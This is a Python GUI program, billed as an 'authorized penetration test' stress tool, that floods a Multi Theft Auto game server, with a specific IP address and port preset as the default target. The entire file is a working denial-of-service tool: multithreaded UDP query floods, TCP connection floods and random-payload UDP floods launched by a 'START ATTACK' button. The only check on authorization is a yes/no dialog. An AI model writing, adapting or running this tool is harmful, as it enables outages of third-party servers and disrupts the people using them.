#!/usr/bin/env python3
"""
MTA:SA Server Stress Testing Tool - Authorized Penetration Test
Target: 162.19.133.164:8611
GUI Panel Edition - FIXED
"""

import tkinter as tk
from tkinter import ttk, scrolledtext, messagebox
import socket
import random
import string
import threading
import time
import ipaddress
from datetime import datetime

class MTAServerStresser:
    def __init__(self):
        self.running = False
        self.stats = {"queries": 0, "connections": 0, "failed": 0}
        self.lock = threading.Lock()
        self.threads_active = []
        
    def random_string(self, length=6):
        return ''.join(random.choices(string.ascii_letters + string.digits, k=length))
    
    def mta_query_packet(self):
        """MTA ASE query packet (All-Seeing Eye protocol - byte 0x73)"""
        return b'\x73'
    
    def mta_full_query_packet(self):
        """Detailed ASE query"""
        return b'\x73\x01'
    
    def udp_query_flood(self, ip, port):
        """Flood MTA server with ASE queries via UDP"""
        while self.running:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                sock.settimeout(3)
                
                for _ in range(50):
                    if not self.running:
                        break
                    packet = random.choice([self.mta_query_packet(), self.mta_full_query_packet()])
                    sock.sendto(packet, (ip, port))
                    
                    with self.lock:
                        self.stats["queries"] += 1
                
                sock.close()
            except:
                with self.lock:
                    self.stats["failed"] += 1
    
    def tcp_connection_flood(self, ip, port):
        """Open and hold TCP connections"""
        while self.running:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(5)
                sock.connect((ip, port))
                
                http_req = (
                    f"GET / HTTP/1.1\r\n"
                    f"Host: {ip}:{port}\r\n"
                    f"User-Agent: MTA-Stress-Test/{self.random_string()}\r\n"
                    f"Connection: keep-alive\r\n"
                    f"\r\n"
                ).encode()
                sock.send(http_req)
                
                time.sleep(random.uniform(1, 5))
                
                with self.lock:
                    self.stats["connections"] += 1
                    
                sock.close()
            except:
                try:
                    sock.close()
                except:
                    pass
                with self.lock:
                    self.stats["failed"] += 1
    
    def udp_amplification(self, ip, port):
        """Send packets with source port rotation"""
        while self.running:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                sock.settimeout(2)
                
                for _ in range(100):
                    if not self.running:
                        break
                    payload = bytes(random.choices(range(256), k=random.randint(1, 64)))
                    sock.sendto(payload, (ip, port))
                    
                    with self.lock:
                        self.stats["queries"] += 1
                
                sock.close()
            except:
                with self.lock:
                    self.stats["failed"] += 1
    
    def start_attack(self, ip, port, query_threads=50, conn_threads=20, amp_threads=30):
        self.running = True
        self.stats = {"queries": 0, "connections": 0, "failed": 0}
        
        for i in range(query_threads):
            t = threading.Thread(target=self.udp_query_flood, args=(ip, port), daemon=True)
            t.start()
            self.threads_active.append(t)
        
        for i in range(conn_threads):
            t = threading.Thread(target=self.tcp_connection_flood, args=(ip, port), daemon=True)
            t.start()
            self.threads_active.append(t)
        
        for i in range(amp_threads):
            t = threading.Thread(target=self.udp_amplification, args=(ip, port), daemon=True)
            t.start()
            self.threads_active.append(t)
    
    def stop_attack(self):
        self.running = False
        for t in self.threads_active:
            t.join(timeout=2)
        self.threads_active.clear()


class StressTestGUI:
    def __init__(self, root):
        self.root = root
        self.root.title("MTA:SA Server Stress Test Panel - Authorized Use Only")
        self.root.geometry("800x650")
        self.root.resizable(True, True)
        
        style = ttk.Style()
        style.theme_use('clam')
        
        self.stresser = MTAServerStresser()
        self.monitor_running = False
        
        self.build_gui()
        
    def build_gui(self):
        main_frame = ttk.Frame(self.root, padding=10)
        main_frame.pack(fill=tk.BOTH, expand=True)
        
        # Title
        title_label = tk.Label(
            main_frame, 
            text="MTA:SA Server Stress Test Panel",
            font=("Arial", 16, "bold"),
            fg="#cc0000"
        )
        title_label.pack(pady=(0, 10))
        
        auth_label = tk.Label(
            main_frame,
            text="AUTHORIZED PENETRATION TEST - DO NOT USE WITHOUT PERMISSION",
            font=("Arial", 9, "bold"),
            fg="#ff6600"
        )
        auth_label.pack(pady=(0, 10))
        
        # Target frame
        target_frame = ttk.LabelFrame(main_frame, text="Target Configuration", padding=10)
        target_frame.pack(fill=tk.X, pady=5)
        
        ip_frame = ttk.Frame(target_frame)
        ip_frame.pack(fill=tk.X, pady=5)
        
        ttk.Label(ip_frame, text="Target IP:").pack(side=tk.LEFT, padx=5)
        self.ip_entry = ttk.Entry(ip_frame, width=25, font=("Arial", 11))
        self.ip_entry.pack(side=tk.LEFT, padx=5)
        self.ip_entry.insert(0, "162.19.133.164")
        
        ttk.Label(ip_frame, text="Port:").pack(side=tk.LEFT, padx=5)
        self.port_entry = ttk.Entry(ip_frame, width=8, font=("Arial", 11))
        self.port_entry.pack(side=tk.LEFT, padx=5)
        self.port_entry.insert(0, "8611")
        
        # Thread configuration
        threads_frame = ttk.LabelFrame(main_frame, text="Thread Configuration", padding=10)
        threads_frame.pack(fill=tk.X, pady=5)
        
        ttk.Label(threads_frame, text="Query Threads:").grid(row=0, column=0, padx=5, pady=2, sticky=tk.W)
        self.query_threads_var = tk.IntVar(value=50)
        ttk.Spinbox(threads_frame, from_=10, to=500, textvariable=self.query_threads_var, width=8).grid(row=0, column=1, padx=5, pady=2)
        
        ttk.Label(threads_frame, text="Connection Threads:").grid(row=1, column=0, padx=5, pady=2, sticky=tk.W)
        self.conn_threads_var = tk.IntVar(value=20)
        ttk.Spinbox(threads_frame, from_=5, to=200, textvariable=self.conn_threads_var, width=8).grid(row=1, column=1, padx=5, pady=2)
        
        ttk.Label(threads_frame, text="Amplification Threads:").grid(row=2, column=0, padx=5, pady=2, sticky=tk.W)
        self.amp_threads_var = tk.IntVar(value=30)
        ttk.Spinbox(threads_frame, from_=5, to=300, textvariable=self.amp_threads_var, width=8).grid(row=2, column=1, padx=5, pady=2)
        
        # Control buttons
        btn_frame = ttk.Frame(main_frame)
        btn_frame.pack(fill=tk.X, pady=10)
        
        self.start_btn = ttk.Button(
            btn_frame, 
            text="START ATTACK",
            command=self.start_attack,
            style="red.TButton"
        )
        self.start_btn.pack(side=tk.LEFT, padx=5, expand=True, fill=tk.X)
        
        self.stop_btn = ttk.Button(
            btn_frame, 
            text="STOP",
            command=self.stop_attack,
            state=tk.DISABLED
        )
        self.stop_btn.pack(side=tk.LEFT, padx=5, expand=True, fill=tk.X)
        
        # Stats frame
        stats_frame = ttk.LabelFrame(main_frame, text="Live Statistics", padding=10)
        stats_frame.pack(fill=tk.X, pady=5)
        
        stats_grid = ttk.Frame(stats_frame)
        stats_grid.pack(fill=tk.X)
        
        ttk.Label(stats_grid, text="ASE Queries Sent:", font=("Arial", 10)).grid(row=0, column=0, padx=10, pady=2, sticky=tk.W)
        self.queries_label = ttk.Label(stats_grid, text="0", font=("Arial", 12, "bold"), foreground="#0066cc")
        self.queries_label.grid(row=0, column=1, padx=10, pady=2, sticky=tk.W)
        
        ttk.Label(stats_grid, text="TCP Connections:", font=("Arial", 10)).grid(row=1, column=0, padx=10, pady=2, sticky=tk.W)
        self.conns_label = ttk.Label(stats_grid, text="0", font=("Arial", 12, "bold"), foreground="#009900")
        self.conns_label.grid(row=1, column=1, padx=10, pady=2, sticky=tk.W)
        
        ttk.Label(stats_grid, text="Failed:", font=("Arial", 10)).grid(row=2, column=0, padx=10, pady=2, sticky=tk.W)
        self.failed_label = ttk.Label(stats_grid, text="0", font=("Arial", 12, "bold"), foreground="#cc0000")
        self.failed_label.grid(row=2, column=1, padx=10, pady=2, sticky=tk.W)
        
        ttk.Label(stats_grid, text="Total Packets:", font=("Arial", 10, "bold")).grid(row=3, column=0, padx=10, pady=2, sticky=tk.W)
        self.total_label = ttk.Label(stats_grid, text="0", font=("Arial", 14, "bold"), foreground="#000000")
        self.total_label.grid(row=3, column=1, padx=10, pady=2, sticky=tk.W)
        
        # Status indicator
        self.status_label = tk.Label(
            stats_frame,
            text="IDLE",
            font=("Arial", 12, "bold"),
            fg="#666666"
        )
        self.status_label.pack(pady=5)
        
        # Log area
        log_frame = ttk.LabelFrame(main_frame, text="Attack Log", padding=5)
        log_frame.pack(fill=tk.BOTH, expand=True, pady=5)
        
        self.log_area = scrolledtext.ScrolledText(
            log_frame,
            height=10,
            font=("Consolas", 9),
            bg="#1a1a1a",
            fg="#00ff00",
            insertbackground="white"
        )
        self.log_area.pack(fill=tk.BOTH, expand=True)
        
        # Configure style
        style = ttk.Style()
        style.configure("red.TButton", foreground="red", font=("Arial", 10, "bold"))
        
    def log(self, message):
        timestamp = datetime.now().strftime("%H:%M:%S")
        self.log_area.insert(tk.END, f"[{timestamp}] {message}\n")
        self.log_area.see(tk.END)
        self.root.update_idletasks()
    
    def update_stats(self):
        if not self.monitor_running:
            return
            
        s = self.stresser.stats
        self.queries_label.config(text=str(s["queries"]))
        self.conns_label.config(text=str(s["connections"]))
        self.failed_label.config(text=str(s["failed"]))
        total = s["queries"] + s["connections"] + s["failed"]
        self.total_label.config(text=str(total))
        
        if self.stresser.running:
            self.status_label.config(text="ATTACKING", fg="#ff0000")
        else:
            self.status_label.config(text="STOPPED", fg="#666666")
        
        self.root.after(500, self.update_stats)
    
    def start_attack(self):
        ip = self.ip_entry.get().strip()
        port_str = self.port_entry.get().strip()
        
        try:
            ipaddress.ip_address(ip)
        except:
            messagebox.showerror("Error", "Invalid IP address")
            return
        
        try:
            port = int(port_str)
            if port < 1 or port > 65535:
                raise ValueError
        except:
            messagebox.showerror("Error", "Invalid port (must be 1-65535)")
            return
        
        if not messagebox.askyesno(
            "Confirm Attack",
            f"You have authorization for this test?\n\n"
            f"Target: {ip}:{port}\n"
            f"Query Threads: {self.query_threads_var.get()}\n"
            f"Connection Threads: {self.conn_threads_var.get()}\n"
            f"Amplification Threads: {self.amp_threads_var.get()}\n\n"
            f"Proceed with stress test?"
        ):
            return
        
        self.start_btn.config(state=tk.DISABLED)
        self.stop_btn.config(state=tk.NORMAL)
        
        self.log_area.delete(1.0, tk.END)
        
        self.log(f"[*] Starting stress test against {ip}:{port}")
        self.log(f"[*] Query threads: {self.query_threads_var.get()}")
        self.log(f"[*] Connection threads: {self.conn_threads_var.get()}")
        self.log(f"[*] Amplification threads: {self.amp_threads_var.get()}")
        self.log(f"[*] Attack running...")
        
        attack_thread = threading.Thread(
            target=self.stresser.start_attack,
            args=(
                ip, port,
                self.query_threads_var.get(),
                self.conn_threads_var.get(),
                self.amp_threads_var.get()
            ),
            daemon=True
        )
        attack_thread.start()
        
        self.monitor_running = True
        self.update_stats()
    
    def stop_attack(self):
        self.log("[*] Stopping attack...")
        self.stresser.stop_attack()
        self.monitor_running = False
        
        self.start_btn.config(state=tk.NORMAL)
        self.stop_btn.config(state=tk.DISABLED)
        
        s = self.stresser.stats
        self.log(f"[*] Attack stopped")
        self.log(f"[*] Final stats:")
        self.log(f"    - ASE Queries: {s['queries']}")
        self.log(f"    - TCP Connections: {s['connections']}")
        self.log(f"    - Failed: {s['failed']}")
        self.log(f"    - Total: {s['queries'] + s['connections'] + s['failed']}")
        
        self.status_label.config(text="STOPPED", fg="#666666")


if __name__ == "__main__":
    root = tk.Tk()
    app = StressTestGUI(root)
    root.mainloop()